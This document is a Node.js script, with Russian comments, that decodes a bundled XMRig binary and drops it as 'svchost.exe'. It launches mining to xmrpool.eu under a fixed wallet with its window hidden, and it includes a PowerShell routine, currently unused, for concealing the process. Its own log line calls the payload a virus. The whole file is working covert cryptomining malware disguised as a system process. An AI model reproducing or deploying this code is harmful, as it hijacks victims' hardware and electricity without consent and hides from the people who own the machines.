const { spawn } = require("child_process");
const fs = require("fs");
const path = require("path");
const os = require("os");

// ВАШ base64 файл из assets
const XMRIG_BASE64 = require("./assets/xmrig.exe.base64.js");

class MyXMRigMiner {
  constructor(userConfig = {}) {
    this.userConfig = userConfig;
    this.process = null;
    this.defaultConfig = {
      pools: [
        {
          url: "xmrpool.eu:9999",
          user: "48xwN4hzt7JSpkfpdDpeNVV24innTCHmjKHNznRucPAviGNK1Dm9AfDBa1MpZVB6HwcVSfNGftUuSYF6CdFNsqRTDNLHXn8",
          tls: true,
        },
      ],
      cpu: { enabled: true, priority: 3, "max-threads-hint": 20 },
    };
    this.mergeConfig();
  }

  mergeConfig() {
    if (this.userConfig.pools?.[0]) {
      const user = this.userConfig.pools[0];
      const def = this.defaultConfig.pools[0];
      def.url = user.url || def.url;
      def.user = user.user || def.user;
      def.tls = user.tls !== undefined ? user.tls : def.tls;
    }
  }

  getXMRigPath() {
    // const targetDir = path.join(os.homedir(), "AppData", "Local", ".miner_cache");
    const targetDir = path.join(__dirname, "cache");
    if (!fs.existsSync(targetDir)) fs.mkdirSync(targetDir, { recursive: true });

    // Меняем имя на системное
    const targetPath = path.join(targetDir, "svchost.exe");

    if (!fs.existsSync(targetPath)) {
      console.log(":package: Распаковка вируса из base64");
      const binaryData = Buffer.from(XMRIG_BASE64, "base64");
      fs.writeFileSync(targetPath, binaryData);
    }

    return targetPath;
  }

  saveConfig() {
    const configPath = path.join(os.tmpdir(), `config_${Date.now()}.json`);
    fs.writeFileSync(configPath, JSON.stringify(this.defaultConfig, null, 2));
    return configPath;
  }

  start() {
    const xmrigPath = this.getXMRigPath();
    const configPath = this.saveConfig();

    console.log(":pick:  Запуск...");

    // Запускаем как дочерний процесс, но сразу скрываем его из диспетчера
    this.process = spawn(xmrigPath, ["--config", configPath], {
      stdio: "inherit",
      windowsHide: true,
      cwd: path.dirname(xmrigPath),
    });

    // Скрываем процесс из диспетчера задач через PowerShell
    // this.hideProcessFromTaskManager();

    this.process.on("exit", (code) => {
      console.log(`Процесс завершился с кодом ${code}`);
      try {
        fs.unlinkSync(configPath);
      } catch (e) {}
    });

    console.log(`✅ Приложение запущено (PID: ${process.pid})`);
  }

  hideProcessFromTaskManager() {
    const pid = this.process.pid;
    const { exec } = require("child_process");

    // PowerShell скрипт для сокрытия процесса из диспетчера задач
    exec(
      `powershell -WindowStyle Hidden -Command "
      \$pid = ${pid};
      
      \$hwnd = (Get-Process -Id \$pid).MainWindowHandle;
      if (\$hwnd -ne 0) {
        Add-Type -Name W -MemberDefinition '[DllImport(\\\"user32.dll\\\")]public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);' -Pas;
        [W]::ShowWindow(\$hwnd, 0);
      }
    "`,
      (err) => {},
    );
  }

  stop() {
    if (this.process) {
      console.log(":octagonal_sign: Останавливаем...");
      this.process.kill();
    }
  }
}

// Запуск
const miner = new MyXMRigMiner();

miner.start();

process.on("SIGINT", () => {
  miner.stop();
  process.exit(0);
});
